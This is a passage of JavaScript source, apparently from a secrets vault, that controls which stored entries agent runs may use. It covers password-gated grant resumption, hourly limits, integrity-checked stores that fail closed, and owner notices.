  const resumeMember = (key, gid) => { const d = load(); if (!d || !pressOpened(d, key) || (d.opened[key].resumed && d.opened[key].resumed[gid])) { if (d && owes()) heard([key]); return { ok: true, resumed: false }; } const opened = { ...d.opened, [key]: { at: d.opened[key].at, resumed: { ...(d.opened[key].resumed || {}), [gid]: now() } } }; const r = save({ runnable: d.runnable, always: d.always, opened }); if (!r.ok) return r; heard([key]); return { ok: true, resumed: true }; };
  // lane vault-use-grants round 9 (MAJOR item 4): the owner's OWN writer — the 「谁可以用…」 picker Save, proven with 验证是你 —
  // RESUMES a member the owner ADDS with 验证是你 to a PRESS-opened entry (one another conversation's «Always» holds open). A
  // resume is a REVEAL-class act — ↻ (resumeGrant) itself refuses it without the second password — so the wrapper resumes ONLY
  // when (a) this Save was PROVEN with 验证是你 (the route's `reauthed:true` flag, which a widening Save already requires) AND
  // (b) the member is one this Save ADDED (absent from the row before). That member is the OWNER's act: born resumed, said in the
  // window as runnable, run by:grant — on the base it ran; the inverted model wrongly paused it and credited the owner with a
  // pause («paused by you»). A click-only Save (no 验证是你), a narrowing, or an unchanged re-save adds nothing and resumes
  // NOTHING — the owner's OTHER paused grants stay paused (round 10 MAJOR: r9 resumed EVERY member on ANY landed Save, so a
  // click-only narrowing un-paused a grant the second password should have gated). An AGENT's request (addMember, the «Always» /
  // request path) does NOT resume. We wrap the ONE writer so every caller agrees (the route AND a test that holds the same
  // useGrants instance); the door's own «Always» rollback uses `rawSetRow` (the UNWRAPPED writer — it restores a prior row, it
  // must never resume). Idempotent via the module WeakMap SETROW_RAW (NOT an underscore-prefixed property on useGrants — such a
  // write reads as a session field to the census): the TRUE raw writer is stashed first, so a second door over the same useGrants
  // (a test's `mk()`) does not double-wrap and every door's rollback gets the real raw (the resume closure reads the SHARED store
  // through `load`, so the first door's wrapper serves every door correctly).
  const rawSetRow = useGrants && typeof useGrants.setRow === 'function' ? (SETROW_RAW.get(useGrants) || useGrants.setRow.bind(useGrants)) : null;
  if (rawSetRow && !SETROW_RAW.has(useGrants)) {
    SETROW_RAW.set(useGrants, rawSetRow);
    useGrants.setRow = (id, row, opts = {}) => {
      if (opts && opts.reauthed === true) { const o = ownerLoad({ carry: false }); if (o.held) return o.held; }   // 主开发 r3147 (1): THE ONE DOOR — its carries owed to the resume's load below (the Save writes first, as always)   // 主开发 r3040 (b): an owner's Save while held — its resume reads the unread store's marks: refused by name, nothing written
      let before = new Set();
      try { const p = useGrants.publicFor(id); before = new Set(((p && p.to) || []).map((m) => m && m.grant).filter(Boolean)); } catch { }   // the row's members BEFORE this write — so only the ones this Save ADDS are born resumed
      const r = rawSetRow(id, row, opts);
      if (r && r.ok && opts && opts.reauthed === true) { try { const d = load(); if (d && pressOpened(d, id)) { const pub = useGrants.publicFor(id); for (const m of (pub && pub.to) || []) if (m && m.grant && !before.has(m.grant)) resumeMember(id, m.grant); } } catch { } }   // a 验证是你-proven Save: resume ONLY the member it added
      return r;
    };
  }
  const hourOwed = [];   // slots given back while the store could not be written (the vault locked meanwhile): out of the count all the same (主开发 r17899)
  const hourWin = (d, hk) => { const a = ((d && d.policyHours && d.policyHours[hk]) || []).filter((t) => t > now() - 3600e3); for (const x of hourOwed) { const i = x.hk === hk ? a.indexOf(x.ts) : -1; if (i >= 0) a.splice(i, 1); } return a; };
  const hourPaid = (hk) => { for (let i = hourOwed.length - 1; i >= 0; i--) if (hourOwed[i].hk === hk) hourOwed.splice(i, 1); };   // a save took the counts of that hour: none of them is owed any more
  /** BOOK a judge call synchronously (no check-then-write race): over the limit ⇒ { ok:false }, a store that cannot be written ⇒ + `unwritten`; else +now(), on its way to the disk, and its token. Nobody is asked before it is there
   *  (`onDisk`: row B-574d; not there in time ⇒ the caller gives the slot back). */
  // round 5 (MINOR, item 6): prune EXPIRED pairs (every timestamp older than the hour) FIRST, so the HOUR_MAX=64 cap never
  // evicts a LIVE conversation×entry pair in favour of a dead one — r4 kept ≤ 64 keys sorted, so after 64 pairs a live pair's
  // count was lost on a restart and the hour bound reset for it. (bodyOf / hoursOf stay now()-independent so the mark verifies.)
  const reserveHour = (hk) => { const d = load(); if (!d || d.refused) return { ok: false, unwritten: true }; const a = hourWin(d, hk); if (a.length >= POLICY_PER_HOUR) return { ok: false }; const ts = now(); const kept = {}; for (const [k, v] of Object.entries(d.policyHours || {})) { const live = (v || []).filter((t) => t > now() - 3600e3); if (live.length) kept[k] = live; } const r = save({ runnable: d.runnable, always: d.always, policyHours: { ...kept, [hk]: [...a, ts] } }); if (!r.ok) return { ok: false, unwritten: true }; hourPaid(hk); return { ok: true, ts }; };
  /** A refused judgment frees ITS slot (one occurrence of the token) so the hour is not spent on a NO. */
  const releaseHour = (hk, ts) => {
    const d = load(); let r = null;
    if (d && !d.refused) { const arr = hourWin(d, hk); const i = arr.indexOf(ts); if (i < 0) return; arr.splice(i, 1); const next = { ...d.policyHours }; if (arr.length) next[hk] = arr; else delete next[hk]; r = save({ runnable: d.runnable, always: d.always, policyHours: next }); }
    if (r && r.ok) hourPaid(hk); else { hourOwed.push({ hk, ts }); if (hourOwed.length > HOUR_MAX) hourOwed.shift(); }
  };
  /** The owner's For-you row when the run store fails closed (round 3, MAJOR item 2): a log line is not enough. */
  function noteRefused(why) {
    if (!userTodos || refusedNoted === why) return;
    refusedNoted = why;
    try {
      userTodos.add('vault', {
        origin: 'vault', kind: 'notice', urgency: 'high', by: 'system', sessionName: 'Vault',
        text: 'The vault-run store could not be trusted — every entry is off until you switch it on',
        detail: `data/${STORE_FILE}: ${why}.\nEvery entry is OFF for agent runs and every standing grant is paused — nothing runs until you open the Vault window and switch each entry on again (that re-marks the store; being granted is not enough — the switch is the allow-list). No value was given out.`,
        i18n: { text: { key: 'The vault-run store could not be trusted — every entry is off until you switch it on' }, detail: [{ key: 'The vault-run store ({why}) could not be trusted — every entry is OFF for agent runs and every standing grant is paused; nothing runs until you switch each entry on again in the Vault window (that re-marks it; a grant is not enough — the switch is the allow-list). No value was given out.', params: { why } }] },
        action: { type: 'vault-store-refused' },
      });
    } catch (e) { log(`the store-refused notice could not be filed (${e.message})`); }
  }
  // round 4 (MAJOR item 4): a vault-use member in data/grants.json whose mac no longer verifies (a forged, widened-`except`, or
  // replayed older row) is dropped by the grants reader — this names it ONCE in the For-you tray (the grants writer's onStale).
  function noteGrantStale(resource) {
    if (!userTodos) return;
    const r = String(resource || '');
    try {
      userTodos.add('vault', {
        origin: 'vault', kind: 'notice', urgency: 'high', by: 'system', sessionName: 'Vault',
        text: 'A stored value’s sharing could not be trusted — a grant was dropped and paused',
        detail: `data/grants.json: a «Used with no card by» grant for ${r} did not match the vault’s mark (a forged, widened or replayed row) and was dropped. Open the Vault window and set who may use it again. No value was given out.`,
        i18n: { text: { key: 'A stored value’s sharing could not be trusted — a grant was dropped and paused' }, detail: [{ key: 'data/grants.json: a sharing grant for {resource} did not match the vault’s mark (a forged, widened or replayed row) and was dropped. Set who may use it again in the Vault window. No value was given out.', params: { resource: r } }] },
        action: { type: 'vault-grant-stale' },
      });
    } catch (e) { log(`the grant-stale notice could not be filed (${e.message})`); }
  }
  // round 12 (MAJOR M3): a switch-ON that put the run list over its cap turned the OLDEST entries (by last toggle) OFF — a
  // no-silent-failures telling. ONE For-you notice names how many and which; the owner re-opens any they still need. No action
  // type (the Vault window is where they switch back on, as the notice says) — kept off the For-you action registry's census.
  function noteEvicted(ids) {
    if (!userTodos || !Array.isArray(ids) || !ids.length) return;
    const n = ids.length, list = ids.slice(0, 12).join(', ') + (ids.length > 12 ? ', …' : '');
    try {
      userTodos.add(VAULT_INBOX_KEY, {
        origin: 'vault', kind: 'notice', urgency: 'high', by: 'system', sessionName: 'Vault',
        text: 'Vault entries were switched off — the run list was full',
        detail: `Switching an entry on for agent runs put the list over its limit of ${ENTRY_MAX}, so the ${n} oldest (by when you last switched them on) turned off: ${list}. Nothing ran for them; switch any you still need on again in the Vault window. No value was given out.`,
        i18n: { text: { key: 'Vault entries were switched off — the run list was full' }, detail: [{ key: 'Switching an entry on for agent runs put the list over its limit of {max}, so the {n} oldest (by when you last switched them on) turned off: {list}. Nothing ran for them; switch any you still need on again in the Vault window. No value was given out.', params: { max: ENTRY_MAX, n, list } }] },
      });
    } catch (e) { log(`the eviction notice could not be filed (${e.message})`); }
  }
  /** The store as the vault vouches for it — null unless unlocked. Read once per unlock (the epoch), kept in memory. */
  /** `carry: false` (the owner's Save's door only, 主开发 r3147): the store is read and its hold judged, but the migration carries
   *  (carryAlways / carryWild) stay OWED to the next load — the Save's own write comes before them, as it always did */
  function load({ carry = true } = {}) {
    if (vaultState() !== 'unlocked') return null;
    if (db && dbEpoch === vault.epoch()) { if (carry && carryOwed) runCarries(); else if (carry && notesOwed) unasked(judgeNotes); return db; }
    if (owes()) {   // row B-574d: a change of this life is on its way to the disk, or was not taken by it yet: what memory holds is newer than the file (which would read as «an older copy»), whatever lock came between
      if (way.key && way.key.mark === vault.macOf(MARK_LABEL, way.key.body)) { db = way.now; dbEpoch = vault.epoch(); if (!way.text) hand(); carryOwed = true; if (carry) runCarries(); return db; }
      way.landed = way.seq; way.text = null;   // (another vault by now: nothing that the one before it marked stands here)
    }
    let next = { gen: lastGen, runnable: new Set(), suspended: new Set(), always: [], policies: {}, policyRevoked: [], policyApproved: {}, policyHours: {}, opened: {}, touched: {}, pressing: [] };
    // THE STORE READ (主开发 r2920, the store-read law's own for this store): a READ that failed is no state — the store is HELD (the
    // door stays closed for runs, every owner switch refused by name, nothing written over the file) and read again OFF THE LOOP until it
    // answers; «missing» right after «unreadable» is read once more before it counts as a new store; torn bytes are kept aside once.
    if (storeHeld) { next.refused = storeHeld.why; next.held = true; db = next; dbEpoch = vault.epoch(); return db; }   // held: no read on the loop — the read again answers
    let read;
    try { const b = readBounded(FILE, STORE_MAX); read = { text: b.toString('utf8'), buf: b }; } catch (e) { read = { error: e }; }
    const a = lawOf(SR.storeAnswer(read, { valid: STORE_VALID }));
    if (a === 'held') { next.refused = storeHeld.why; next.held = true; db = next; dbEpoch = vault.epoch(); return db; }
    let raw = null, why = null;
    if (a.state === 'data') raw = a.value;
    else if (a.state === 'corrupt') {   // bytes that were READ and are no store: kept aside once, the door fails closed (below); a copy that fails HOLDS the store
      why = `unreadable (${a.code})`;
      const k = keepTornAside(read.buf);
      tornAside = k; k.then((kept) => { if (tornAside === k) tornAside = null; if (!kept) hold('not set aside', null, TORN_UNKEPT); }, () => { if (tornAside === k) tornAside = null; hold('not set aside', null, TORN_UNKEPT); });   // a keep that threw: held, read again
    }
    if (raw && !why) {
      try {
        const cand = { gen: Number.isSafeInteger(raw.gen) && raw.gen >= 0 ? raw.gen : -1, runnable: new Set((Array.isArray(raw.runnable) ? raw.runnable : []).filter((id) => typeof id === 'string' && VI.parseRef(id))), suspended: new Set((Array.isArray(raw.suspended) ? raw.suspended : []).filter((id) => typeof id === 'string' && VI.parseRef(id))), always: (Array.isArray(raw.always) ? raw.always : []).filter(okAlways).map((a) => ({ conv: a.conv, key: a.key, until: a.until, entries: a.entries.filter((x) => typeof x === 'string').slice(0, 64), at: Number(a.at) || null, by: String(a.by || 'user').slice(0, 40), ...(typeof a.templateHash === 'string' ? { templateHash: a.templateHash, templateBytes: Number(a.templateBytes) || 0 } : {}), ...(typeof a.todoId === 'string' && /^ut-[\w-]{1,40}$/.test(a.todoId) ? { todoId: a.todoId } : {}) })), policies: policiesOf(raw.policies), policyRevoked: revokedOf(raw.policyRevoked), policyApproved: approvedOf(raw.policyApproved), policyHours: hoursOf(raw.policyHours), opened: openedOf(raw.opened), touched: touchedOf(raw.touched), pressing: (Array.isArray(raw.pressing) ? raw.pressing : []).filter(okPress).slice(-PRESS_MAX).map(pressOf) };
        const want = vault.macOf(MARK_LABEL, bodyOf(cand));
        const got = typeof raw.mark === 'string' && /^[0-9a-f]{64}$/.test(raw.mark) ? raw.mark : null;   // the review: a non-hex mark threw in timingSafeEqual
        if (!(want && got && cand.gen >= 0 && crypto.timingSafeEqual(Buffer.from(got, 'hex'), Buffer.from(want, 'hex')))) why = 'its mark does not verify';
        else if (cand.gen < lastGen) why = `an older copy (generation ${cand.gen} < ${lastGen}) — a replay`;
        else { next = cand; lastGen = cand.gen; next.pressing = [...cand.pressing.map((r) => pressing.get(r.id) || r), ...[...pressing.values()].filter((x) => !cand.pressing.some((r) => r.id === x.id))]; }   // (locked and unlocked while presses wait: their notes are the ones they hold)
      } catch (e) { why = `its mark could not be judged (${(e && e.code) || 'error'})`; }
    } else if (!raw && lastGen > 0) why = 'the store is gone (it held the owner\'s switches a moment ago)';   // round 3 (MAJOR item 2): an in-life deletion is not a first boot
    if (why) {
      // lane vault-use-grants round 3 (MAJOR item 2): a store that fails its mark is NOT silently «empty» for a DENY-list —
      // it FAILS CLOSED: every entry is closed for runs AND every standing grant is paused (`refused`) until the owner re-marks
      // (any owner write re-saves a fresh verified store), the audit line is true, and the owner is told in a For-you row.
      next.refused = why;
      audit('vault-run-store-refused', { why: `data/${STORE_FILE}: ${why} — FAIL CLOSED (every entry closed for runs, every standing grant paused until you re-mark)` });
      log(`data/${STORE_FILE}: ${why} — fail closed`);
      noteRefused(why);
    }
    db = next; dbEpoch = vault.epoch(); takeIn(next);
    carryOwed = true;
    if (carry) runCarries();
    return db;
  }
  function judgeNotes() { notesOwed = false; if (useGrants && db && !db.refused && db.pressing.length) notesOwed = pressesOfBefore(); }
  function runCarries() { carryOwed = false; unasked(() => { judgeNotes(); if (useGrants && db && !db.refused && db.always.length) carryAlways(); if (useGrants && db && !db.refused) carryWild(); }); }
  /** lane vault-use-grants: THE CARRY — the verified store's «always» rows (command shapes) become vault-use members (each
   *  entry × the conversation × the shape's hosts × its end), then the store keeps none; ONE audit line says how many. */
  function carryAlways() {
    // r3130 (a) + r3205 (round wg20wcxhh, its readers): ONE carry of the list (one read of the marks). While the marks are HELD nothing
    // was carried, so every row STAYS whole for the next read; else a row keeps ONLY the entries that waited (an UNDECIDED row) — an
    // entry already carried is never carried again, so the owner's ✕ or 除了 on it since stands
    // B-574d: they leave this file once the grants they became are ON DISK (grants-store.js landing); where those did not land, they stay and are carried again at the next read
    let c = null; const old = db.always;
    const carry = () => { try { c = useGrants.carry(old, { toolOfWild: VR.wildcardToolOf }); } catch (e) { log(`the «always» rows could not be carried (${e.message}) — they stay in data/${STORE_FILE}`); return { ok: false }; } return { ok: true }; };
    const r = landing(useGrants, carry, () => carriedAlways(c || {}, old));
    if (r && typeof r.then === 'function') r.then((x) => { if (x && x.half) { carryOwed = true; log(`the «always» rows carried into the vault-use grants are not on disk yet — they stay in data/${STORE_FILE}`); } }, (e) => log(`the «always» rows could not leave data/${STORE_FILE} (${(e && (e.code || e.name)) || 'error'})`));
  }
  function carriedAlways(c, old) {
    if (!db || db.refused) return { ok: true };   // (locked or read again meanwhile: the next read carries them)
    const waited = new Set((Array.isArray(c.waitedFor) ? c.waitedFor : []).map((x) => `${x.row}\n${x.resource}\n${x.conv}`));   // r3275 (6): by ROW as well as entry × conversation
    // 主开发 r17882: the list as it is NOW, never `old`: what a person switched off while the carry waited stays off, and a row that was not in what was carried stays whole
    const left = (a, i) => (i < 0 ? a : { ...a, entries: (Array.isArray(a.entries) ? a.entries : []).filter((id) => waited.has(`${i}\n${id}\n${a.conv}`)) });
    const keep = c.held || (!Array.isArray(c.waitedFor) && c.waits) ? db.always.slice() : db.always.map((a) => left(a, old.indexOf(a))).filter((a) => a.entries.length);   // r3275 (6): an answer that waits but names nothing keeps EVERY row (fail closed)
    for (const k of ['carried', 'expired', 'hostless', 'failed', 'legacy', 'waits']) c[k] = Number(c[k]) || 0;
    const r = save({ runnable: db.runnable, always: keep });
    onDisk().then((ok) => { const saved = r.ok && ok;
    audit('vault-run-always-carried', { carried: c.carried, expired: c.expired, hostless: c.hostless, failed: c.failed, legacy: c.legacy, waits: c.waits, rows: c.carried + c.expired + c.hostless + c.failed + c.waits, saved });   // r3205: the rows that wait are counted
    log(`data/${STORE_FILE}: ${c.carried} «always» member(s) carried into the vault-use grants (${c.expired} expired, ${c.hostless} with no host)${saved ? '' : ' — the store is not rewritten yet: carried again at a start before it is'}`); });
    return { ok: true };
  }
  /** r3 (MAJOR 1 — the acceptance: the 2.369.363/.364 carry wrote legacy aws «always» members as `*.amazonaws.com` with NO tool;
   *  r2's row rules then refused every other conversation's write on the entry): THE WILDCARD CARRY, once per unlock — each such
   *  member gets the CLI the tool table names for its wildcard (aws), through the ONE writer; one nobody can name stays a LEGACY
   *  member («legacy wildcard: any tool» on its chip) and the owner is told ONCE per hub life (noteLegacyWild). */
  function carryWild() {
    let c = null;
    try { c = useGrants.carryWildcards(VR.wildcardToolOf); } catch (e) { log(`the legacy wildcard grants could not be read (${e.message})`); return; }
    if (!c || !c.ok) return;
    if (c.healed.length || c.failed) audit('vault-use-wildcard-carried', { healed: c.healed.map((h) => ({ entry: h.resource, principal: h.principal, host: h.host, tool: h.tool })), legacy: c.legacy.length, failed: c.failed });
    if (c.healed.length) log(`${c.healed.length} legacy wildcard grant host(s) now name the tool that minted them (${[...new Set(c.healed.map((h) => `${h.host} → ${h.tool}`))].join(', ')})`);
    noteLegacyWild(c.legacy);
  }
  const legacyNoted = new Set();
  function noteLegacyWild(list) {
    if (!userTodos || !Array.isArray(list) || !list.length) return;
    const fresh = list.filter((l) => !legacyNoted.has(`${l.resource}\n${l.principal}\n${l.host}`));
    if (!fresh.length) return;
    for (const l of fresh) legacyNoted.add(`${l.resource}\n${l.principal}\n${l.host}`);
    const labelOf = (id) => { try { const r = VI.parseRef(id), row = r && rowOf(r); return String((row && row.label) || id).slice(0, 80); } catch { return String(id).slice(0, 80); } };
    const where = [...new Set(list.map((l) => `${l.host} (${labelOf(l.resource)})`))].slice(0, 12).join(', ');
    try {
      userTodos.add(VAULT_INBOX_KEY, {
        origin: 'vault', kind: 'notice', urgency: 'high', by: 'system', sessionName: 'Vault',
        text: 'An older «Always» lets any program reach a wildcard host — set its tool',
        detail: `A grant carried from an older version covers ${where} for ANY program: it was stored before a wildcard host named the one tool that uses it. Its chip in the Vault window says «legacy wildcard: any tool». Take it back (✕) and press «Always» on the next run of that tool — the new grant names its tool. No value was given out.`,
        i18n: { text: { key: 'An older «Always» lets any program reach a wildcard host — set its tool' }, detail: [{ key: 'A grant carried from an older version covers {where} for ANY program: it was stored before a wildcard host named the one tool that uses it. Its chip in the Vault window says «legacy wildcard: any tool». Take it back (✕) and press «Always» on the next run of that tool — the new grant names its tool. No value was given out.', params: { where } }] },
      });
    } catch (e) { log(`the legacy wildcard notice could not be filed (${e.message})`); }
  }
  /** `back`: what was let through goes back, and stands in memory whether or not the vault can mark it just now (switchesBack) */
  function save(next0, { back = false } = {}) {
    { const h = heldNow(); if (h) return h; }   // 主开发 r2920: the store is HELD (or its torn bytes' copy in flight) — refused BY NAME, nothing written over the unread file
    const next = { suspended: (db && db.suspended) || new Set(), policies: (db && db.policies) || {}, policyRevoked: (db && db.policyRevoked) || [], policyApproved: (db && db.policyApproved) || {}, policyHours: (db && db.policyHours) || {}, opened: (db && db.opened) || {}, touched: (db && db.touched) || {}, pressing: (db && db.pressing) || [], ...next0, gen: Math.max(lastGen, Number(db && db.gen) || 0) + 1 };   // lane vault-use-grants (R4): a save that names no policy / per-hour counter keeps them; (round 2) a save that names no `suspended` keeps it; (round 7) a save that names no `opened` keeps it; (round 12) a save that names no `touched` clock keeps it
    // round 7 (MAJOR item 2, bound invariant): if a stored RESUMED set would be truncated, NAME it — the dropped marks fail
    // CLOSED (those members become paused on the next read), never an un-pause, so a cap is safe but never silent.
    for (const k of Object.keys(next.opened || {})) { const n = Object.keys((next.opened[k] && next.opened[k].resumed) || {}).length; if (n > AP_MAX) audit('vault-run-pause-bound', { store: STORE_FILE, entry: k, resumed: n, cap: AP_MAX, dropped: n - AP_MAX, effect: 'the marks past the cap fail closed (those members stay paused)' }); }
    if ((next.runnable ? next.runnable.size : 0) > ENTRY_MAX || Object.keys(next.opened || {}).length > ENTRY_MAX) audit('vault-run-pause-bound', { store: STORE_FILE, runnable: next.runnable ? next.runnable.size : 0, opened: Object.keys(next.opened || {}).length, cap: ENTRY_MAX, effect: 'the entries past the cap turn OFF on reload (every member paused — fail closed)' });   // round 9: the cap is on runnable AND opened together, so an entry past it reloads OFF — the words are now true
    const signed = signedOf(next);
    if (!signed && !back) return named('vault_locked');
    db = next; dbEpoch = vault.epoch(); lastGen = next.gen;
    // round 10 (MINOR): the cap bites in MEMORY too. `bodyOf` capped `runnable`/`opened` on disk, but `db = next` kept the UNCAPPED
    // set, so an entry past the bound ran ON for the rest of the unlock and only read OFF after a reload (a silent switch-off). round
    // 11 (MINOR): trim the live sets with the SAME `keepNewest` bodyOf uses — by the opened-at stamp (oldest dropped, never the entry
    // the owner just toggled), reconcile `opened` to the kept `runnable` (fail closed) — so memory and disk keep the SAME set and the
    // same order a restart restores (r10's `slice(-ENTRY_MAX)` over insertion order diverged from the sorted disk array on reload).
    // round 12 (MAJOR M3): evict by the `touched` clock (the LAST toggle — never `opened[id].at`, 0 for a manual ON); NAME what
    // the cap dropped so setRunnable answers the truth AFTER the trim and the owner is told in For you; reconcile `touched` to the
    // kept runnable ∪ suspended so memory == disk (bodyOf already filtered it the same way).
    let evicted = [];
    if (db.runnable.size > ENTRY_MAX) { const kept = new Set(keepNewest(db.runnable, db.touched, ENTRY_MAX)); evicted = [...db.runnable].filter((k) => !kept.has(k)); evicted.forEach((k) => roomed.add(k)); db.runnable = kept; db.opened = Object.fromEntries(Object.entries(db.opened || {}).filter(([k]) => kept.has(k))); }
    if (db.suspended && db.suspended.size > ENTRY_MAX) db.suspended = new Set(keepNewest(db.suspended, db.touched, ENTRY_MAX));
    db.touched = Object.fromEntries(Object.entries(db.touched || {}).filter(([k]) => db.runnable.has(k) || (db.suspended && db.suspended.has(k))));
    isNow(db, signed);
    return { ok: true, ...(evicted.length ? { evicted } : {}) };
  }
  // ── THE WAY OF THE RUN LIST TO THE DISK (row B-574d, 主开发 r18248) ──
  // A change is in memory at once, marked there and then (the vault may be locked by the time it is written), and handed to the store writer: no write of it holds the hub's loop. WHO ASKED HEARS OF THE LANDING, by the grants store's own
  // road (GS.note: the reply of a request, the step of a press). Not on the disk ⇒ what was given is taken back in memory and what was taken away stays (VR.narrowerRuns); the writer tries again by itself with that
  // `way`: the newest state `now` with its number `seq`; `landed`, the number of the one on the disk, `disk`; `low`: what stands if nothing after `disk` lands, over EVERY state since (an entry switched off and on again while the disk took
  // neither is off, as whoever switched it was told); `air`: the write in flight, with its own `low`; `text`: the bytes to write, null while a locked vault cannot mark them; `key`: the last body marked, with its mark (of which vault it is)
  const way = { seq: 0, landed: 0, now: null, disk: null, low: null, air: null, text: null, key: null };
  const asked = new Set(), roomed = new Set();   // the acts whose asker waits for its answer · the entries that the cap turned off for another one's sake (nobody switched them off: VR.narrowerRuns `room`)
  let offNews = [], pressActs = null;   // { seq, ids }: what the cap turned off for a person's own switch, told once that is on the disk · the acts of the press that is being made (standOpen)
  const owes = () => way.seq > way.landed;
  const W = () => writer || require('../store-writer.js').storeWriter();
  const narrower = (d, m) => VR.narrowerRuns(d, m, { max: ENTRY_MAX, room: (id) => { try { return roomed.has(id) && !!rowOf(VI.parseRef(id)); } catch { return false; } } });
  /** is something given for the entry `id` that the disk may not have yet */
  const inAir = (id) => owes() && narrower(way.low, way.now).gave.has(id);
  /** THE LIST A RUN IS JUDGED BY: what stands whatever becomes of the write that is on its way. A switch, a ↻ or a policy that the disk may not have yet lets nothing through; what is taken away is away. (What the judge let through
   *  before is a memory of its own, no person's giving: as memory has it) */
  const sure = () => {
    const d = load(); if (!d || d !== way.now || !owes()) return d;
    const { low } = way, policies = Object.fromEntries(Object.entries(d.policies || {}).filter(([id, p]) => low.policies[id] && low.policies[id].text === p.text));
    return { ...low, runnable: new Set([...d.runnable].filter((id) => low.runnable.has(id))), policies, policyApproved: d.policyApproved };
  };
  function signedOf(d) { const body = bodyOf(d), mark = vault.macOf(MARK_LABEL, body); return mark ? { body, mark } : null; }
  /** what a read of the file gave */
  function takeIn(d) { Object.assign(way, { now: d, disk: d, low: d, air: null, landed: way.seq }); offNews = []; roomed.clear(); }
  /** `d` is the state from here on */
  function isNow(d, signed) {
    for (const id of roomed) if (d.runnable.has(id) || d.suspended.has(id)) roomed.delete(id);
    way.now = d; way.seq++; way.low = narrower(way.low || d, d).stays; if (way.air) way.air.low = narrower(way.air.low, d).stays;
    hand(signed);
  }
  /** `signed`: null where the vault cannot mark it just now (locked, mostly): nothing is written till a later state is marked, or the next unlock marks this one (load) */
  function hand(signed) {
    if (signed === undefined) signed = vaultState() === 'unlocked' ? signedOf(way.now) : null;
    if (signed) way.key = signed;
    way.text = signed ? `${JSON.stringify({ ...JSON.parse(signed.body), mark: signed.mark }, null, 1)}\n` : null;
    W().dirty(FILE, { name: 'vault-run.write', memory: true, mode: 0o600, rank: 0, answers: true, urgent: true,
      produce: () => { if (!way.text) return null; way.air = { seq: way.seq, now: way.now, low: way.now }; return way.text; }, onWritten: (ok, e) => (ok ? wentOut() : stayed(e)) });
  }
  function wentOut() {
    const a = way.air; if (!a) return;
    Object.assign(way, { air: null, disk: a.now, low: a.low, landed: a.seq });
    if (a.now.refused) { delete a.now.refused; delete a.low.refused; try { vault.contentsChanged && vault.contentsChanged('switch'); } catch { } }   // (the file that could not be trusted is written over by one that the vault marked)
    for (const x of asked) if (x.seq <= way.landed) asked.delete(x);
    offSaid();
  }
  /** what the cap turned off for a person's own switch: told once that switch is on the disk, and only of what is off yet */
  function offSaid() {
    const told = offNews.filter((n) => n.seq <= way.landed); offNews = offNews.filter((n) => n.seq > way.landed);
    for (const n of told) { const off = n.ids.filter((id) => !way.now.runnable.has(id)); if (off.length) noteEvicted(off); }
  }
  function stayed(err) {
    way.air = null;
    if (err && err.code === 'EDROPPED') return;   // (nothing failed: the same is made again, its thread was lost with it)
    notKept((err && err.code) || null);
  }
  /** WHAT WAS GIVEN AND IS ON NO DISK IS TAKEN BACK, the vault locked by now or not: whoever asked is told so, and the file is made to say it by its next write */
  function notKept(why) {
    if (!owes()) return;
    const was = way.now, { gave, less } = narrower(way.low, was);
    for (const a of asked) if (a.gives && a.seq > way.landed) { a.back = true; asked.delete(a); }
    if (!less) return;
    const d = { ...way.low, policyRevoked: was.policyRevoked, policyHours: was.policyHours, pressing: was.pressing, gen: ++lastGen };
    if (db) db = d;
    offNews = offNews.map((n) => ({ ...n, ids: n.ids.filter((id) => !d.runnable.has(id)) })).filter((n) => n.ids.length);
    isNow(d);
    if (!gave.size) return;
    audit('vault-run-not-saved', { entries: [...gave].slice(0, 64), why });
    log(`data/${STORE_FILE} was not saved (${why || 'not yet'}): what was given for ${gave.size} entr${gave.size === 1 ? 'y' : 'ies'} is taken back; what was taken away stays so and is written by itself`);
    try { vault.contentsChanged && vault.contentsChanged('switch'); } catch { }
  }
  /** A PERSON'S ACT on the entries `ids`, just made or found as asked: its asker's answer waits for the disk, and says which half of it stands (`takes`: it takes away, whatever the disk has) */
  function heard(ids, { takes = false } = {}) {
    if (!owes()) return;
    const of = (s) => ids.some((id) => s.has(id)), act = { seq: way.seq, gives: of(narrower(way.low, way.now).gave), takes: takes || of(narrower(way.disk || way.now, way.now).took), back: false, hear };
    if (pressActs) pressActs.push(act);
    if (GS.note(act) || pressActs) asked.add(act);
  }
  /** WHOEVER ASKED FOR `acts` HEARS WHAT STANDS OF THEM, once, inside the writer's own settle (the grants store's words: hearActs) */
  function hear(acts, answer, { press = false } = {}) {
    let over = false;
    const end = (ok) => {
      if (over) return; over = true;
      const on = ok && !!way.text, lost = acts.filter((a) => a.back || (!on && a.seq > way.landed)), w = lost.length ? W().whyNotDurable(FILE) : null, why = (w && (w.code || w.why)) || null;
      if (lost.some((a) => a.gives && !a.back)) notKept(why);
      for (const a of acts) asked.delete(a);
      const gives = lost.some((a) => a.gives), takes = !on && lost.some((a) => a.takes);
      answer(gives || takes ? { ok: false, half: gives && takes ? 'both' : gives ? 'given' : 'taken', why } : { ok: true });
    };
    try { W().durable(FILE, { answer: end, press }); } catch { end(false); }
  }
  /** the list as it stands now is on the disk, within `timeoutMs` (the writer's bound for a person, where none is named) → true | false */
  const onDisk = async (timeoutMs = null) => { const { seq } = way; try { return (await W().durable(FILE, timeoutMs ? { timeoutMs } : {})) && way.landed >= seq; } catch { return false; } };

  // ── THE ROWS a run may reference (each store lists its own; a value is read only for a run) ──
  const sourceOf = (store) => { try { const g = sources[store]; const s = typeof g === 'function' ? g() : null; return s && typeof s.vaultRows === 'function' ? s : null; } catch { return null; } };
  function rowOf(ref) {
    const src = sourceOf(ref.store);
    if (!src) return null;
    let rows = [];
    try { rows = src.vaultRows() || []; } catch { rows = []; }
    const raw = rows.find((r) => r && String(r.entry) === ref.entry && String(r.field) === ref.field);
    return raw ? VI.rowOf(ref.store, raw) : null;
  }
  /** what a person knows an entry by, by its reference (row B-0848: a full list of who is left out of it is named so) → the Vault window's own name of it, '' where it has none */
  const labelOf = (id) => { const ref = VI.parseRef(String(id || '')); return ref ? VI.nameSeen(rowOf(ref)) : ''; };
  // ── WHOSE AN AGENT'S ENTRY IS (row B-c902, 主开发 r16360) ──
  /** An agent's entry is named by the id its conversation had as it stored it; a resume as a copy gives that conversation another one, and the name of the entry stays. So it is the caller's own
   *  where it stands under an id the caller has (PURE ownsAgentEntry), or where the conversation that was called so WHEN THE VALUE WAS SEALED is the caller by now: the Task Groups' list of the
   *  changes says it, the one rule a job's value goes by too (src/vault-job.js storedBy). What was stored under the old id after the change is of that id opened again, a conversation
